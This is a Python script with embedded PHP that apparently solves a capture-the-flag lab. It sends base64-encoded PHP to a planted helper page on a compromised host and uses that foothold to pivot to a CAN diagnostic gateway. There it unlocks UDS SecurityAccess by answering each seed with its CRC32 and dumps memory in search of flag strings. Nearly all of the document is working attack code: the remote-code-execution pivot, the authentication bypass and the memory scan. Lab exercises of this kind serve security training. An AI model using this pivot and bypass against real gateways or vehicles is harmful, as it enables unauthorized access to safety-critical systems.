#!/usr/bin/env python3
"""Read SQ9's CAN diagnostic gateway through the temporary PeakBoard PHP helper.

Run only after deploying the helper on box 1 and routing box 1 to the CAN subnet.
The script unlocks UDS SecurityAccess with CRC32(seed), reads short memory
windows, and reports flags found in the live response. No flag is embedded.
"""

import argparse
import base64
import json
import re
import sys
from urllib.parse import urljoin

import requests


PHP = r'''
$gateway = __GATEWAY__;
$port = __PORT__;
$start = __START__;
$end = __END__;
$step = __STEP__;
$fp = @fsockopen($gateway, $port, $errno, $errstr, 3);
if (!$fp) { echo "CONNECT_ERROR $errno $errstr\n"; return; }
stream_set_timeout($fp, 1);

function sq9_frame($id, $data) {
    return pack('N', $id) . str_pad($data, 8, "\0");
}
function sq9_read_frame($fp, $deadline) {
    $raw = '';
    while (strlen($raw) < 12 && microtime(true) < $deadline) {
        $part = fread($fp, 12 - strlen($raw));
        if ($part === false || $part === '') continue;
        $raw .= $part;
    }
    if (strlen($raw) !== 12) return null;
    return [unpack('N', substr($raw, 0, 4))[1], substr($raw, 4)];
}
function sq9_send_single($fp, $can_id, $payload) {
    if (strlen($payload) > 7) throw new Exception('single-frame payload too long');
    fwrite($fp, sq9_frame($can_id, chr(strlen($payload)) . $payload));
}
function sq9_recv_uds($fp, $request_id, $reply_id, $service) {
    $deadline = microtime(true) + 2;
    $all = '';
    $length = 0;
    while (microtime(true) < $deadline) {
        $f = sq9_read_frame($fp, $deadline);
        if ($f === null) break;
        [$id, $d] = $f;
        if ($id !== $reply_id) continue;
        $pci = ord($d[0]);
        if (($pci >> 4) === 0) {
            $payload = substr($d, 1, $pci & 0x0f);
            if ($payload === '') continue;
            if (ord($payload[0]) === $service + 0x40 || ord($payload[0]) === 0x7f) return $payload;
        } elseif (($pci >> 4) === 1) {
            $length = (($pci & 0x0f) << 8) | ord($d[1]);
            $all = substr($d, 2);
            fwrite($fp, sq9_frame($request_id, "\x30\0\0")); // ISO-TP flow control
        } elseif (($pci >> 4) === 2 && $length > 0) {
            $all .= substr($d, 1);
            if (strlen($all) >= $length) {
                $payload = substr($all, 0, $length);
                if (ord($payload[0]) === $service + 0x40 || ord($payload[0]) === 0x7f) return $payload;
                $length = 0;
                $all = '';
            }
        }
    }
    return null;
}
function sq9_query($fp, $request_id, $reply_id, $payload) {
    sq9_send_single($fp, $request_id, $payload);
    return sq9_recv_uds($fp, $request_id, $reply_id, ord($payload[0]));
}

$request_id = 0x7e7;
$reply_id = 0x7ef;
$session = sq9_query($fp, $request_id, $reply_id, "\x10\x03");
if ($session === null || ord($session[0]) !== 0x50) {
    echo "SESSION_FAILED\n";
    fclose($fp);
    return;
}
foreach ([1, 3] as $level) {
    $reply = sq9_query($fp, $request_id, $reply_id, "\x27" . chr($level));
    if ($reply === null) { echo "SEED_TIMEOUT level=$level\n"; continue; }
    if (ord($reply[0]) === 0x7f) {
        echo "SEED_NRC level=$level code=" . bin2hex($reply) . "\n";
        continue;
    }
    if (ord($reply[0]) !== 0x67 || ord($reply[1]) !== $level || strlen($reply) < 6) {
        echo "SEED_UNEXPECTED level=$level code=" . bin2hex($reply) . "\n";
        continue;
    }
    $seed = substr($reply, 2, 4);
    if ($seed === "\0\0\0\0") {
        echo "ALREADY_UNLOCKED level=$level\n";
        continue;
    }
    $key = pack('N', crc32($seed));
    $unlock = sq9_query($fp, $request_id, $reply_id, "\x27" . chr($level + 1) . $key);
    if ($unlock === null || ord($unlock[0]) !== 0x67 || ord($unlock[1]) !== $level + 1) {
        echo "UNLOCK_FAILED level=$level response=" . ($unlock === null ? 'timeout' : bin2hex($unlock)) . "\n";
        fclose($fp);
        return;
    }
    echo "UNLOCKED level=$level\n";
}

$tail = '';
$hits = 0;
$seen = [];
for ($address = $start; $address < $end; $address += $step) {
    // ALFID 0x14: four address bytes followed by one size byte.
    $payload = "\x23\x14" . pack('N', $address) . chr($step);
    $reply = sq9_query($fp, $request_id, $reply_id, $payload);
    if ($reply === null || ord($reply[0]) !== 0x63) { $tail = ''; continue; }
    $bytes = substr($reply, 1);
    $joined = $tail . $bytes;
    if (preg_match_all('/THM\{[^}\r\n]{1,128}\}/', $joined, $matches, PREG_OFFSET_CAPTURE)) {
        foreach ($matches[0] as $match) {
            [$flag, $offset] = $match;
            $flag_address = $address - strlen($tail) + $offset;
            if (isset($seen[$flag_address])) continue;
            $seen[$flag_address] = true;
            echo 'FOUND address=0x' . sprintf('%08x', $flag_address) . ' flag=' . $flag . "\n";
            $hits++;
        }
    }
    $tail = substr($joined, -128);
}
echo "DONE hits=$hits range=0x" . dechex($start) . "-0x" . dechex($end) . "\n";
fclose($fp);
'''


def parse_int(value: str) -> int:
    return int(value, 0)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('--box1', required=True, help='box 1 URL or IP, e.g. http://MACHINE_IP')
    parser.add_argument('--gateway', required=True, help='CAN gateway IP reachable from box 1')
    parser.add_argument('--port', type=int, default=29536)
    parser.add_argument('--helper', default='/pb_exec.php', help='temporary PHP helper path on box 1')
    parser.add_argument('--start', type=parse_int, default=0x0000, help='start address (default: 0x0000)')
    parser.add_argument('--end', type=parse_int, default=0x3000, help='exclusive end address (default: 0x3000)')
    parser.add_argument('--step', type=parse_int, default=0x20, help='bytes per ReadMemory request, max 0xff')
    parser.add_argument('--batch', type=int, default=64, help='memory requests per HTTP call')
    args = parser.parse_args()
    if not (1 <= args.step <= 0xFF and args.batch > 0 and args.start >= 0 and args.end > args.start):
        parser.error('invalid memory range, step, or batch')
    base = args.box1 if '://' in args.box1 else 'http://' + args.box1
    helper = urljoin(base.rstrip('/') + '/', args.helper.lstrip('/'))
    session = requests.Session()
    all_found = []
    for start in range(args.start, args.end, args.step * args.batch):
        end = min(args.end, start + args.step * args.batch)
        code = (PHP.replace('__GATEWAY__', json.dumps(args.gateway))
                   .replace('__PORT__', str(args.port))
                   .replace('__START__', str(start))
                   .replace('__END__', str(end))
                   .replace('__STEP__', str(args.step)))
        response = session.post(helper, data={'c': base64.b64encode(code.encode()).decode()}, timeout=45)
        response.raise_for_status()
        print(response.text, end='', flush=True)
        if 'CONNECT_ERROR' in response.text or 'SESSION_FAILED' in response.text or 'UNLOCK_FAILED' in response.text:
            return 2
        all_found.extend(re.findall(r'THM\{[^}\r\n]{1,128}\}', response.text))
    return 0 if all_found else 1


if __name__ == '__main__':
    sys.exit(main())
